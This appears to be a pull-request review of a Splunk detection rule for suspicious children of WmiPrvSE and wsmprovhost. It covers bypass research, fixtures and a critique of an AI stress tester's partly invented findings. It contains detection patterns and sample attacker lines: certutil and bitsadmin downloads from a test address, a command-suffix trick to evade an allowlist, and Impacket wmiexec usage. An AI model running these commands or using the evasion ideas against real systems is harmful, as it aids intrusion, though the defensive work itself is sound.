# REVIEW: DAC-WIN-0014 — WmiPrvSE / wsmprovhost unusual children (Sysmon 1)

## As-is
- Matched Sysmon Event ID 1 where `ParentImage` ended in `\wmiprvse.exe` or `\wsmprovhost.exe` and `Image` ended in one of seven names: powershell, cmd, rundll32, mshta, wscript, cscript, regsvr32.
- In one line: "a WMI or WinRM host started one of seven well-known binaries, by file name only."
- Platform: Splunk, ``windows_sysmon`` macro (defined in `config/sourcetype_map.yaml`, not edited). No `index=`.
- Fields read: `ParentImage`, `Image`, `CommandLine`, `ParentCommandLine`, `User`. `ParentCommandLine` was used in `stats` but missing from `required_fields`.
- ATT&CK (checked in `enterprise-attack-19.2.json`, neither revoked nor deprecated): T1047 Windows Management Instrumentation, tactic execution (https://attack.mitre.org/techniques/T1047/); T1021.006 Windows Remote Management, tactic lateral-movement (https://attack.mitre.org/techniques/T1021/006/). Mapping unchanged.
- Housekeeping found: author was `Threat Detection Engineering` (repo convention is `DaC`); the file name says `service-installed-4697-via-security-audit` but the rule is Sysmon 1 WMI/WinRM children (not renamed here, see open questions); `DAC-WIN-0113` carries tag `remapped_from:DAC-WIN-0014` and overlaps this rule.

## After
- Same parents, same seven children, plus:
  - `pwsh.exe` (PowerShell 7) under either parent.
  - `certutil.exe` under either parent.
  - `bitsadmin.exe` under `wsmprovhost.exe` only.
  - Child matched on the Image basename **or** the PE `OriginalFileName` (powershell.exe, pwsh.dll, cmd.exe, rundll32.exe, mshta.exe, wscript.exe, cscript.exe, regsvr32.exe, certutil.exe, bitsadmin.exe), so a renamed copy still matches.
- Output adds `first_seen`, `last_seen`, `images`, `original_file_names`.
- `required_fields` now lists everything the query reads (`EventCode`, `OriginalFileName`, `ParentCommandLine` added). Description states the phase caught and the gaps. Author set to `DaC`.
- `telemetry_validated` stays `false`. Status stays `experimental`.

## Evidence used
| Fact | Source |
|---|---|
| WmiPrvSE children certutil, cscript, mshta, msiexec, regsvr32, rundll32, verclsid, wscript are suspicious; cmd.exe is noisy and only flagged with script-host/LOLBin names in its command line; WerFault and `msiexec /i` are filtered as legitimate | https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_wmiprvse_susp_child_processes.yml |
| WmiPrvSE starting powershell.exe or pwsh.exe, matched by Image or OriginalFileName `PowerShell.EXE` / `pwsh.dll`; false positives AppvClient, CCM, WinRM | https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_wmiprvse_spawns_powershell.yml |
| Any WmiPrvSE child: "False positives are expected", needs SYSTEM/LogonId filters | https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_wmiprvse_spawning_process.yml |
| wsmprovhost children cmd, sh, bash, powershell, pwsh, wsl, schtasks, certutil, whoami, bitsadmin; false positive "Legitimate WinRM usage" | https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_winrm_susp_child_process.yml |
| OriginalFileName values certutil.exe, cscript.exe, mshta.exe, powershell.exe, pwsh.dll, regsvr32.exe, rundll32.exe, wscript.exe | https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_renamed_binary_highly_relevant.yml |
| OriginalFileName `Cmd.Exe` | https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_cmd_assoc_execution.yml |
| OriginalFileName `bitsadmin.exe` | https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_bitsadmin_download.yml |
| pwsh.exe reports OriginalFileName `pwsh.dll` | https://github.com/PowerShell/PowerShell/issues/14614 |
| Sysmon Event ID 1 records OriginalFileName and CommandLine (real lab log) | https://media.githubusercontent.com/media/splunk/attack_data/master/datasets/attack_techniques/T1047/atomic_red_team/windows-sysmon.log ; https://learn.microsoft.com/sysinternals/downloads/sysmon |
| Impacket wmiexec shell is `cmd.exe /Q /c` with output to `\\127.0.0.1\<share>`; parent is WmiPrvSE | https://github.com/fortra/impacket/blob/master/examples/wmiexec.py ; https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_hktl_impacket_lateral_movement.yml |
| Atomic T1047 tests incl. "WMI Execute rundll32" and "Impacket wmiexec.py" | https://github.com/redcanaryco/atomic-red-team/blob/master/atomics/T1047/T1047.md |
| Atomic T1021.006 "Invoke-Command ... -ScriptBlock {whoami}" | https://github.com/redcanaryco/atomic-red-team/blob/master/atomics/T1021.006/T1021.006.md |
| certutil `-urlcache -f` download; bitsadmin `/create` `/addfile` `/resume` download and execute | https://lolbas-project.github.io/lolbas/Binaries/Certutil/ ; https://lolbas-project.github.io/lolbas/Binaries/Bitsadmin/ |

## Bypass research
| bypass | technique | source URL | telemetry OK | noise | decision | reason |
|---|---|---|---|---|---|---|
| PowerShell 7 `pwsh.exe` instead of powershell.exe | T1047 / T1021.006 | https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_wmiprvse_spawns_powershell.yml ; https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_winrm_susp_child_process.yml | yes (Image, OriginalFileName) | same as existing powershell branch | added | Same engine as powershell.exe, which was already matched |
| Renamed copy of an in-scope binary (svc.exe, OriginalFileName PowerShell.EXE) | T1036.003 used with T1047/T1021.006 | https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_renamed_binary_highly_relevant.yml | yes (OriginalFileName in Sysmon 1, https://media.githubusercontent.com/media/splunk/attack_data/master/datasets/attack_techniques/T1047/atomic_red_team/windows-sysmon.log) | low (same binaries, new name) | added | Exact OriginalFileName match, so no new binaries enter scope |
| certutil download from WmiPrvSE or WinRM | T1047 / T1021.006 + T1105 | https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_wmiprvse_susp_child_processes.yml ; https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_winrm_susp_child_process.yml ; https://lolbas-project.github.io/lolbas/Binaries/Certutil/ | yes | low-medium (both Sigma rules list it at high, FP "Unknown" / "Legitimate WinRM usage") | added | Listed for both parents by public rules |
| bitsadmin download under WinRM | T1021.006 + T1197 | https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_winrm_susp_child_process.yml ; https://lolbas-project.github.io/lolbas/Binaries/Bitsadmin/ | yes | medium | added, wsmprovhost only | No public source opened lists it for WmiPrvSE, so scoped down (near-miss fixture) |
| Any child of WmiPrvSE not in an allowlist (DeepSeek F1) | T1047 | https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_wmiprvse_spawning_process.yml | yes | high ("False positives are expected") | dropped | Needs an org baseline and LogonId/User filters this repo does not have |
| Command-line token fallback for any child (`hidden`, `bypass`, `-nop`, `iex`) (DeepSeek F2b) | T1059.001 | none opened for this parent | yes | high (bare `hidden` / `bypass` match ordinary admin scripts) | dropped | Overlaps DAC-WIN-0107; no noise data |
| whoami / schtasks under wsmprovhost | T1021.006 | https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_winrm_susp_child_process.yml ; https://github.com/redcanaryco/atomic-red-team/blob/master/atomics/T1021.006/T1021.006.md | yes | unknown (Sigma cites "Internal Research"; FP "Legitimate WinRM usage") | deferred | Open question; near-miss fixture documents the gap |
| msiexec / verclsid under WmiPrvSE | T1047 | https://github.com/SigmaHQ/sigma/blob/master/rules/windows/process_creation/proc_creation_win_wmiprvse_susp_child_processes.yml | yes | medium (msiexec needs a `/i` filter) | deferred | Keep this PR small; candidate follow-up |
| Grandchild (cmd.exe -> mshta.exe) (DeepSeek F4) | T1047 | DeepSeek only | yes (ParentProcessGuid) | n/a | not changed | Single-event rule; the cmd.exe hop still alerts. Lineage needs a separate correlation rule |
| WMI / PowerShell work done in-process with no child (e.g. remoting cmdlets) | T1047 / T1021.006 | https://github.com/redcanaryco/atomic-red-team/blob/master/atomics/T1021.006/T1021.006.md | not with Sysmon 1 | n/a | not detectable with this log source | Needs WMI-Activity or PowerShell 4104 telemetry |
| SCCM `ccmsetup` / monitoring-tool allowlist on CommandLine (DeepSeek FP1, FP2) | n/a | DeepSeek only | yes | n/a | dropped | A CommandLine substring allowlist is attacker-controlled: `cmd.exe /c evil.exe & rem ccmsetup` would be suppressed. The sample command lines were not sourced |
| `winrm_admins.csv` / `jump_hosts.csv` lookups (DeepSeek FP3) | n/a | DeepSeek only | n/a | n/a | dropped | Lookups do not exist in the repo; left as tuning guidance in `false_positives` |

## Unverified ideas
- Quoted `ParentImage`, `\\?\` prefixes, 8.3 names and trailing spaces in `Image` (DeepSeek F3, F5): no source shows Sysmon 1 writing these; the Splunk attack_data Sysmon log shows plain unquoted full paths. Not implemented.
- `winrshost.exe` as a third parent (present in DAC-WIN-0113): no primary source opened in this review.
- `powershell_ise.exe` as a child: in the renamed-binary list, but no source opened ties it to these parents.
- Splunk `stats ... by User`: whether rows with a null `User` are dropped. Not confirmed from Splunk docs; Sysmon 1 normally carries `User`.
- Behaviour of the stats/regex on live Splunk: not run.

## Tests / fixtures
- `tests/cases/DAC-WIN-0014/`: 12 synthetic fixtures (6 malicious, 2 benign, 4 near-miss). Status: synthetic, not run on Splunk (no runner in this repo).
- Local Python stand-in of the SPL (reads the regex literals straight from the rule YAML and from `origin/main`), 12/12 match expectation:

| fixture | old rule | new rule | expected |
|---|---|---|---|
| malicious_wmiexec_cmd_q_c_admin_share_output | alert | alert | alert |
| malicious_wmi_execute_rundll32 | alert | alert | alert |
| malicious_wmiprvse_pwsh7_child | miss | alert | alert |
| malicious_wmiprvse_certutil_urlcache_download | miss | alert | alert |
| malicious_wsmprovhost_renamed_powershell | miss | alert | alert |
| malicious_wsmprovhost_bitsadmin_transfer | miss | alert | alert |
| benign_wmiprvse_werfault | no | no | no |
| benign_wmiprvse_msiexec_install | no | no | no |
| near_miss_explorer_parent_powershell | no | no | no |
| near_miss_wmiprvse_bitsadmin_out_of_scope | no | no | no |
| near_miss_wsmprovhost_whoami_documented_gap | no | no | no (known gap) |
| near_miss_grandchild_mshta_under_cmd | no | no | no (known gap) |

- `python3 pipelines/validate/validate_repo.py`: OK, 945 detections. CI `validate`: see PR checks.

## Ponytail findings
- Renamed binary missed -> `wsmprovhost.exe` -> `C:\Users\Public\svc.exe` with OriginalFileName `PowerShell.EXE` -> match `OriginalFileName` against the same in-scope names.
- PowerShell 7 missed -> `WmiPrvSE.exe` -> `C:\Program Files\PowerShell\7\pwsh.exe` -> add `pwsh` / `pwsh.dll`.
- certutil download missed -> `WmiPrvSE.exe` -> `certutil.exe -urlcache -f http://192.0.2.10/p.bin ...` -> add `certutil`.
- bitsadmin under WinRM missed -> `wsmprovhost.exe` -> `bitsadmin /addfile 1 http://... ` -> add, scoped to wsmprovhost.
- `required_fields` incomplete -> a pipeline without `ParentCommandLine` passes the field check but the `parent_command_lines` column is always empty -> list `ParentCommandLine`, `OriginalFileName`, `EventCode`.
- Speed: `EventCode=1` stays in the base search and the parent filter runs before any child eval, so the child regexes only see WmiPrvSE/wsmprovhost events.
- Every regex literal in `match()` and `replace()` uses double-escaped backslashes (`\\.exe$`, `^.*\\\\`); checked by parsing the SPL literals in the stand-in.
- cmd.exe stays broad -> SigmaHQ 8a582fe2 calls it noisy -> kept so wmiexec `cmd.exe /Q /c` still alerts; noise documented in `false_positives`.

## Stress-testing notes (Sarvam `deepseekv4.1-flash-1214`, report at `/workspace/tools/stress-reports/DAC-WIN-0014.md`, not committed)
- Useful: renamed binary (F2), pwsh (F5), lineage gap (F4), the CCM/WinRM false-positive themes.
- Wrong or unsafe: said the rule had 6 children (it had 7); proposed an any-child inversion (high noise per Sigma d21374ff); proposed CommandLine substring allowlists that an attacker can satisfy; invented `.csv` lookups; claimed quoted/space-padded paths with no source.
- Deterministic pre-checks (no bare `index=`, no single-backslash `match()`) passed on both the old and new query.

## Open questions
1. DAC-WIN-0113 is a remap of this rule. Which one should stay canonical, and should the other be tagged `needs-review`?
2. Rename the file to match the content (it still says `service-installed-4697`)? Skipped here because the detectionAtlas index keys on the path.
3. Add `whoami` / `schtasks` under wsmprovhost (Sigma 5cc2cda8) once there is noise data?

## Reviewer status
- Merge approved by Debarshi in chat ("Stress test on DAC-WIN-0014 and merge the fixes on github"), subject to green CI `validate`.
